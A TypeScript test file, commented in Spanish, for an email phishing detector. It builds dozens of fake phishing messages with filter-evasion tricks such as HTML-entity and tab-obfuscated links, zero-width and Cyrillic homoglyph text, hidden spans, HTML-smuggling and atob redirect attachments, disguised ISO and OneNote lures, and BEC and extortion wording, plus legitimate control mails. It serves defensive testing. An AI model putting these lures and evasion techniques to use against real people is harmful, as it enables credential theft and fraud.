// Batería de phishing evasivo: técnicas reales para esquivar filtros, con datos inventados.
// Cada caso de phishing debe dar al menos «sospechoso» y llevar su detección; los de control, no.
import { describe, expect, it } from 'vitest';
import { analyzeEmail } from '../../src/analyzers';
import { mixedScriptWords, unLeet } from '../../src/analyzers/content';
import { extractBareDomains } from '../../src/analyzers/links';
import { parseEml } from '../../src/parser';
import { foldConfusables } from '../../src/utils/domains';
import { hiddenInsideWords, htmlToText, stripHidden } from '../../src/utils/html';

const utf8ToBase64 = (s: string) => btoa(String.fromCharCode(...new TextEncoder().encode(s)));

const b64 = (s: string) => utf8ToBase64(s).replace(/.{76}/g, '$&\r\n');

function mail(o: { from: string; subject: string; text?: string; html?: string; extra?: string[]; parts?: string[]; domain?: string }) {
  const d = o.domain ?? (/@([^>]+)>?$/.exec(o.from)?.[1] ?? 'x.example');
  const head = [
    'Received: from mail.' + d + ' (mail.' + d + ' [198.51.100.20]) by mx.correo.example with ESMTPS; Mon, 14 Dec 2026 09:00:01 +0000',
    `Authentication-Results: mx.correo.example; spf=pass smtp.mailfrom=${d}; dkim=pass header.d=${d}; dmarc=pass header.from=${d}`,
    `From: ${o.from}`,
    'To: Ana Pérez <ana@correo.example>',
    `Subject: ${o.subject}`,
    'Date: Mon, 14 Dec 2026 09:00:00 +0000',
    `Message-ID: <a1b2c3.${Math.random().toString(36).slice(2)}@${d}>`,
    'MIME-Version: 1.0',
    ...(o.extra ?? []),
  ];
  const parts: string[] = [];
  if (o.text !== undefined) parts.push(`Content-Type: text/plain; charset=utf-8\r\nContent-Transfer-Encoding: base64\r\n\r\n${b64(o.text)}`);
  if (o.html !== undefined) parts.push(`Content-Type: text/html; charset=utf-8\r\nContent-Transfer-Encoding: base64\r\n\r\n${b64(o.html)}`);
  parts.push(...(o.parts ?? []));
  const body = parts.map((p) => `--B\r\n${p}`).join('\r\n') + '\r\n--B--\r\n';
  return [...head, 'Content-Type: multipart/mixed; boundary="B"', '', body].join('\r\n');
}
const att = (name: string, type: string, content: string | Uint8Array) =>
  `Content-Type: ${type}; name="${name}"\r\nContent-Disposition: attachment; filename="${name}"\r\nContent-Transfer-Encoding: base64\r\n\r\n${btoa(typeof content === 'string' ? content : String.fromCharCode(...content)).replace(/.{76}/g, '$&\r\n')}`;

const CASES: Record<string, string> = {
  '01 buzón lleno (dominio propio)': mail({
    from: 'Servicio de correo <avisos@portal-mailcenter.com>',
    subject: 'Tu buzón ha alcanzado el 99% de su capacidad',
    html: '<p>Hola ana@correo.example,</p><p>Tu buzón está lleno y dejarás de recibir mensajes en 24 horas. Verifica tu cuenta para ampliar el espacio gratis.</p><p><a href="https://portal-mailcenter.com/webmail/login.php?u=ana@correo.example">Ampliar almacenamiento</a></p>',
  }),
  '02 documento compartido SharePoint': mail({
    from: 'Laura Gómez via SharePoint <no-reply@docs-share-online.net>',
    subject: 'Laura Gómez ha compartido "Nóminas 2026.xlsx" contigo',
    html: '<p>Laura Gómez ha compartido un archivo contigo.</p><p><b>Nóminas 2026.xlsx</b></p><a href="https://docs-share-online.net/s/8f7a6">Abrir</a><p>Microsoft respeta tu privacidad.</p>',
  }),
  '03 dominio desnudo en texto plano': mail({
    from: 'Banco Aurora <info@noticias-clientes.net>',
    subject: 'Actualización obligatoria de seguridad',
    text: 'Estimado cliente:\nSu cuenta será suspendida. Para evitarlo confirme sus datos en bancoaurora-clientes.com/verificar antes de mañana.\nGracias.',
  }),
  '04 entidades HTML en href': mail({
    from: 'Correos <info@seguimiento-envios.net>',
    subject: 'Tu paquete está retenido',
    html: '<p>Tu envío está retenido por falta de pago de 1,99 €.</p><a href="&#104;&#116;&#116;&#112;&#115;&#58;&#47;&#47;pago-aduanas.top/p">Pagar ahora</a>',
  }),
  '05 javascript con tabulador': mail({
    from: 'Soporte <soporte@helpdesk-it.net>',
    subject: 'Acción requerida',
    html: '<a href="java&#9;script:alert(1)">Ver mensaje</a><p>Verifica tu contraseña hoy.</p>',
  }),
  '06 area/iframe/base/meta': mail({
    from: 'Avisos <avisos@cliente-portal.net>',
    subject: 'Factura pendiente',
    html: '<base href="https://descargas-facturas.top/"><map name="m"><area href="factura/ver" shape="rect"></map><img usemap="#m" src="cid:x"><iframe src="https://descargas-facturas.top/i"></iframe><div style="background:url(https://rastreo.top/p.gif)">Factura</div>',
  }),
  '07 texto con zero-width que finge dominio': mail({
    from: 'PayPal <service@cuenta-servicio.net>',
    subject: 'Movimiento inusual',
    html: '<a href="https://cuenta-servicio.net/x">https://www.pay​pal.com/signin</a>',
  }),
  '08 quishing (QR como imagen)': mail({
    from: 'Seguridad IT <it@soporte-mfa.net>',
    subject: 'Acción requerida: reactiva la autenticación en dos pasos',
    html: '<p>Tu autenticación multifactor caduca hoy. Escanea el código QR con tu móvil para reactivarla y no perder el acceso.</p><img src="cid:qr123">',
    parts: [att('qr.png', 'image/png', '\x89PNG\r\n\x1a\n0000')],
  }),
  '09 adjunto ISO': mail({
    from: 'Contabilidad <admin@facturas-proveedor.net>',
    subject: 'Factura 2026-1182',
    text: 'Adjunto la factura pendiente.',
    parts: [att('Factura_2026_1182.iso', 'application/octet-stream', 'CD001' + '\0'.repeat(40))],
  }),
  '10 adjunto OneNote': mail({
    from: 'Envíos <admin@facturas-proveedor.net>',
    subject: 'Documento',
    text: 'Abre el documento y haz doble clic en "Ver".',
    parts: [att('Documento.one', 'application/onenote', '\xe4\x52\x5c\x7b\x8c\xd8\xa7\x4d' + '\0'.repeat(30))],
  }),
  '11 ZIP con LNK y contraseña en el cuerpo': mail({
    from: 'RRHH <rrhh@empresa-nominas.net>',
    subject: 'Nómina diciembre',
    text: 'Adjunto tu nómina. Contraseña del archivo: 1234',
    parts: [att('nomina.zip', 'application/zip', 'PK\x03\x04' + '\0'.repeat(30))],
  }),
  '12 correo anidado .eml': mail({
    from: 'Ana <reenvios@buzon-reenvio.net>',
    subject: 'Fwd: aviso',
    text: 'Te reenvío esto.',
    parts: [
      'Content-Type: message/rfc822\r\nContent-Disposition: attachment; filename="aviso.eml"\r\n\r\nFrom: PayPal <service@paypal-resolucion.top>\r\nSubject: Cuenta limitada\r\nContent-Type: text/html\r\n\r\n<a href="https://paypal-resolucion.top/login">Restaurar acceso</a> Verifica tu contraseña hoy.',
    ],
  }),
  '13 invitación ics': mail({
    from: 'Calendario <calendar@agenda-reuniones.net>',
    subject: 'Invitación: Revisión salarial',
    text: 'Te han invitado a una reunión.',
    parts: [att('invite.ics', 'text/calendar', 'BEGIN:VCALENDAR\r\nBEGIN:VEVENT\r\nSUMMARY:Revisión salarial\r\nDESCRIPTION:Accede con tu cuenta corporativa: https://login-corporativo.top/o365\r\nEND:VEVENT\r\nEND:VCALENDAR')],
  }),
  '14 buzón de voz con redirección base64': mail({
    from: 'Voicemail <vm@central-telefonia.net>',
    subject: 'Nuevo mensaje de voz (0:42)',
    text: 'Tienes un mensaje de voz. Abre el adjunto para escucharlo.',
    parts: [att('Voicemail_0042.htm', 'text/html', `<script>window.location.href = atob("${btoa('https://login-ms365.top/?e=ana@correo.example')}")</script>`)],
  }),
  '15 adjunto HTML document.write(atob)': mail({
    from: 'Fax <fax@central-telefonia.net>',
    subject: 'Fax recibido',
    text: 'Fax adjunto.',
    parts: [att('fax.html', 'text/html', `<script>document.write(atob("${btoa('<form action=https://x.top/p><input type=password></form>')}"))</script>`)],
  }),
  '16 BEC tarjetas regalo': mail({
    from: 'Carlos Ruiz (Director General) <carlos.ruiz.direccion@gmail.com>',
    domain: 'gmail.com',
    subject: 'Urgente',
    text: 'Hola Ana, ¿estás disponible? Necesito que me hagas un favor discreto. Compra 5 tarjetas regalo de Amazon de 100 € para unos clientes y envíame los códigos por aquí. Estoy en una reunión y no puedo hablar. Gracias.',
  }),
  '17 BEC cambio de cuenta de nómina': mail({
    from: 'Ana Pérez <ana.perez.personal@outlook.com>',
    domain: 'outlook.com',
    subject: 'Cambio de cuenta bancaria',
    text: 'Hola, he cambiado de banco y quiero que la nómina de este mes se ingrese en mi nueva cuenta. ¿Qué datos necesitas? Os paso el nuevo IBAN cuanto antes.',
  }),
  '18 fraude por adelantado (herencia)': mail({
    from: 'Abogado Williams <barrister.williams@gmail.com>',
    domain: 'gmail.com',
    subject: 'Asunto confidencial',
    text: 'Querido amigo, soy abogado de un difunto cliente que dejó una herencia de 4.500.000 USD sin beneficiario. Le propongo compartir el 40% si me envía su nombre completo, dirección y número de teléfono. Responda con total confidencialidad.',
  }),
  '19 sextorsión sin dirección cripto': mail({
    from: 'Hacker <x83jd@protonmail.com>',
    domain: 'protonmail.com',
    subject: 'Tengo acceso a tu dispositivo',
    text: 'He hackeado tu dispositivo y te he grabado con la cámara mientras visitabas webs para adultos. Si no pagas 1200 USD en Bitcoin en 48 horas enviaré el vídeo a todos tus contactos. No intentes contactar con la policía.',
  }),
  '20 marca en la ruta': mail({
    from: 'Aviso <aviso@notificaciones-web.net>',
    subject: 'Verifica tu cuenta',
    html: '<a href="https://notificaciones-web.net/www.bancoaurora.es/login/">Acceder a Banco Aurora</a>',
  }),
  '21 marca como subdominio': mail({
    from: 'PayPal Service <service@cuenta-servicio.net>',
    subject: 'Tu cuenta ha sido limitada',
    html: '<p>Hemos limitado tu cuenta. Inicia sesión para restaurarla.</p><a href="https://www.paypal.com.cuenta-segura-login.net/signin">Iniciar sesión</a>',
  }),
  '22 formulario de Google': mail({
    from: 'Departamento IT <it-soporte@empresa-it.net>',
    subject: 'Validación anual de credenciales',
    html: '<p>Todos los empleados deben validar su usuario y contraseña antes del viernes.</p><a href="https://docs.google.com/forms/d/e/1FAIpQLSf-abc/viewform">Formulario</a>',
  }),
  '23 DocuSign falso': mail({
    from: 'DocuSign <dse@firma-documentos.net>',
    subject: 'Completa con DocuSign: Contrato.pdf',
    html: '<p>Te han enviado un documento para revisar y firmar.</p><a href="https://firma-documentos.net/review">REVISAR DOCUMENTO</a>',
  }),
  '24 nombre PayPaI con I mayúscula': mail({
    from: 'PayPaI <service@notice-pp.net>',
    subject: 'Recibo de pago',
    html: '<p>Has enviado 499,00 € a Juan.</p><a href="https://notice-pp.net/cancel">Cancelar pago</a>',
  }),
  '25 Amazon y teléfono (callback)': mail({
    from: 'Amazon Pedidos <pedidos@tienda-confirmacion.net>',
    subject: 'Tu pedido #112-3344 ha sido procesado',
    text: 'Tu pedido de un iPhone 15 Pro por 1.299,00 € ha sido procesado y se cargará en tu tarjeta. Si no reconoces esta compra, llama al 900 123 456.',
  }),
  '26 texto oculto partiendo palabras': mail({
    from: 'Soporte <soporte@helpdesk-it.net>',
    subject: 'Aviso',
    html: '<p>Tu con<span style="display:none">xq</span>traseña caduca hoy. Ver<span style="font-size:0">zz</span>ifica tu cuenta <a href="https://helpdesk-it.net/p">aquí</a>.</p>',
  }),
  '27 homógrafos cirílicos en el texto': mail({
    from: 'Soporte <soporte@helpdesk-it.net>',
    subject: 'Аviso de sеguridad',
    html: '<p>Tu соntrаsеñа саduса hоy. Vеrifiса tu сuеntа <a href="https://helpdesk-it.net/p">аquí</a>.</p>',
  }),
  '28 leetspeak': mail({
    from: 'Soporte <soporte@helpdesk-it.net>',
    subject: 'V3rifica tu cu3nta',
    html: '<p>Tu c0ntraseña caduca h0y. Verif1ca tu cuenta <a href="https://helpdesk-it.net/p">aquí</a> o será suspendida.</p>',
  }),
  '29 inglés password expiry': mail({
    from: 'IT Helpdesk <helpdesk@corp-it-support.net>',
    subject: 'Your password expires today',
    html: '<p>Your password will expire in 2 hours. Click below to keep your current password.</p><a href="https://corp-it-support.net/keep">Keep same password</a>',
  }),
  '30 portugués': mail({
    from: 'Suporte <suporte@conta-segura.net>',
    subject: 'Sua conta será bloqueada',
    html: '<p>Detectamos atividade suspeita. Confirme seus dados e senha em 24 horas ou sua conta será bloqueada.</p><a href="https://conta-segura.net/x">Confirmar</a>',
  }),
  '31 francés': mail({
    from: 'Support <support@compte-securise.net>',
    subject: 'Votre compte sera suspendu',
    html: '<p>Veuillez confirmer votre mot de passe et vos coordonnées bancaires sous 24 heures, sinon votre compte sera suspendu.</p><a href="https://compte-securise.net/x">Confirmer</a>',
  }),
  '32 enlace con @ y host codificado': mail({
    from: 'Banco <aviso@banco-info.net>',
    subject: 'Mensaje',
    html: '<a href="https://www.bancoaurora.es%2Flogin@%62%61%6e%63%6f-falso.top/">www.bancoaurora.es</a>',
  }),
  '33 IP decimal': mail({
    from: 'Banco <aviso@banco-info.net>',
    subject: 'Mensaje',
    html: '<a href="http://3232235777/login">Acceder</a> Verifica tu contraseña.',
  }),
  '34 IPTV / pirata desde freemail': mail({
    from: 'IP-TV PREMUIM <ventas_8812345@gmx.com>',
    domain: 'gmx.com',
    subject: 'GET NOW BEST IPTV SUBSCRIPTION 1 YEAR',
    extra: ['List-Unsubscribe: <https://iptv-promo.online/unsubscribe?e=ana%40correo.example>'],
    text: '21,000+ Live TV Channels, Movies & Series, 4K. Compatible with Fire Stick. Visit: iptv-stream.net WhatsApp: wa.me/212600000000',
  }),
  '35 legítimo (control)': mail({
    from: 'Laura Gómez <laura@empresa.example>',
    subject: 'Reunión del jueves',
    text: 'Hola Ana, ¿te va bien la reunión del jueves a las 10? He dejado el orden del día en la carpeta compartida. Un saludo.',
  }),
  '36 newsletter legítima (control)': mail({
    from: 'Tienda Ejemplo <news@tienda.example>',
    subject: 'Novedades de diciembre',
    extra: ['List-Unsubscribe: <https://tienda.example/baja>'],
    html: '<p>Descubre las novedades de este mes con un 20% de descuento.</p><a href="https://tienda.example/novedades">Ver novedades</a> <a href="https://tienda.example/baja">Darse de baja</a>',
  }),
  '37 compañero en reunión (control)': mail({
    from: 'Marta Ruiz <marta.ruiz@gmail.com>', domain: 'gmail.com',
    subject: 'Una cosa',
    text: '¿Estás disponible esta tarde? Ahora estoy en una reunión, pero luego te llamo para lo del proyecto. Visita empresa.es/proyecto si quieres ver el avance.',
  }),
  '38 aviso de seguridad interno (control)': mail({
    from: 'Seguridad TI <seguridad@empresa.example>',
    subject: 'Cuidado con las extorsiones por correo',
    text: 'Estos días circulan correos que dicen que te han grabado con la webcam y piden pagar en bitcoin en 48 horas. Son falsos: no pagues y avisa a seguridad. Recuerda activar la verificación en dos pasos.',
  }),
  '39 confirmación de pedido con QR (control)': mail({
    from: 'Cine Ejemplo <entradas@cine.example>',
    subject: 'Tus entradas',
    html: '<p>Gracias por tu compra. Presenta este código QR en la entrada.</p><img src="https://cine.example/qr/123.png" alt="QR">',
  }),
  '40 boletín con mayúsculas y TV (control)': mail({
    from: 'Electro Ejemplo <news@electro.example>',
    subject: 'OFERTAS DE NAVIDAD EN TELEVISORES',
    extra: ['List-Unsubscribe: <https://electro.example/baja>'],
    html: '<p>Smart TV 4K con 20% de descuento. Más información en electro.example/tv.</p><a href="https://electro.example/baja">Darse de baja</a>',
  }),
  '41 factura legítima con PDF (control)': mail({
    from: 'Facturación <facturas@proveedor.example>',
    subject: 'Factura 2026-118',
    text: 'Adjuntamos la factura de diciembre. El pago se realizará por transferencia a la cuenta habitual. Un saludo.',
    parts: [att('factura.pdf', 'application/pdf', '%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj\n%%EOF')],
  }),
  '42 grupo de Google con baja (control)': mail({
    from: 'Pedro <pedro.lopez@gmail.com>', domain: 'gmail.com',
    subject: 'Quedada del sábado',
    extra: ['List-Id: <senderismo.googlegroups.com>', 'List-Unsubscribe: <mailto:senderismo+unsubscribe@googlegroups.com>'],
    text: 'Quedamos el sábado a las 9 en la estación. Ruta en wikiloc.com/ruta-123.',
  }),
  '43 recordatorio de contraseña de su propia empresa (control)': mail({
    from: 'Soporte TI <soporte@empresa.example>',
    subject: 'Tu contraseña caduca en 7 días',
    text: 'Tu contraseña caduca en 7 días. Cámbiala desde el ordenador del trabajo con Ctrl+Alt+Supr. No te pediremos nunca la contraseña por correo.',
  }),
};

/** La detección que debe aparecer en cada caso (además de llegar a «sospechoso»). */
const EXPECTED: Record<string, string> = {
  '01': 'content.pretext', '02': 'content.pretext', '03': 'domain.lookalike', '04': 'content.combo',
  '05': 'links.obfuscated', '06': 'links.embedded', '07': 'links.text-mismatch', '08': 'content.quishing',
  '09': 'attachments.dangerous', '10': 'attachments.dangerous', '11': 'attachments.encrypted-archive',
  '12': 'attachments.nested-email', '13': 'content.pretext', '14': 'attachments.phish-page',
  '15': 'attachments.html-smuggling', '16': 'content.bec', '17': 'content.bec', '18': 'content.advance-fee',
  '19': 'content.extortion', '20': 'links.domain-in-path', '21': 'domain.lookalike', '22': 'links.form-service',
  '23': 'content.combo', '24': 'sender.display-spoof', '25': 'content.callback', '26': 'content.hidden-text',
  '27': 'content.obfuscated-text', '28': 'content.obfuscated-text', '29': 'content.pretext', '30': 'content.combo',
  '31': 'content.combo', '32': 'links.text-mismatch', '33': 'links.obfuscated', '34': 'sender.bulk-freemail',
};

describe('phishing evasivo', () => {
  const cases = Object.entries(CASES);
  it.each(cases.filter(([n]) => !n.includes('control')))('%s', async (name, raw) => {
    const report = await analyzeEmail(parseEml(raw));
    expect(report.score.score, name).toBeGreaterThanOrEqual(30);
    expect(report.findings.map((f) => f.rule)).toContain(EXPECTED[name.slice(0, 2)]);
  });
  it.each(cases.filter(([n]) => n.includes('control')))('%s', async (name, raw) => {
    const report = await analyzeEmail(parseEml(raw));
    expect(report.score.score, name).toBeLessThan(30);
  });
});

describe('funciones de desofuscación', () => {
  it('deshace el leetspeak y avisa de las palabras sospechosas', () => {
    const r = unLeet('tu c0ntrasena y tu cu3nta, modelo a4 y covid19');
    expect(r.text).toContain('contrasena');
    expect(r.text).toContain('cuenta');
    expect(r.words).toEqual(['c0ntrasena', 'cu3nta']);
  });
  it('encuentra palabras con letras cirílicas mezcladas', () => {
    expect(mixedScriptWords('Tu соntrаseña caduca')).toEqual(['соntrаseña']);
    expect(mixedScriptWords('Привет, hola')).toEqual([]);
  });
  it('convierte homógrafos a letras latinas', () => {
    expect(foldConfusables('раураl')).toBe('paypal');
  });
  it('quita el texto oculto aunque esté dentro de otro elemento', () => {
    const html = '<p>con<span style="display:none">xq<span>a</span></span>traseña</p>';
    expect(htmlToText(stripHidden(html))).toBe('contraseña');
    expect(hiddenInsideWords(html)).toBe(1);
  });
  it('extrae dominios escritos sin http', () => {
    expect(extractBareDomains('Entra en banco-falso.com/login. Escríbeme a ana@correo.es o mira el fichero informe.pdf')).toEqual([
      'http://banco-falso.com/login',
    ]);
  });
});
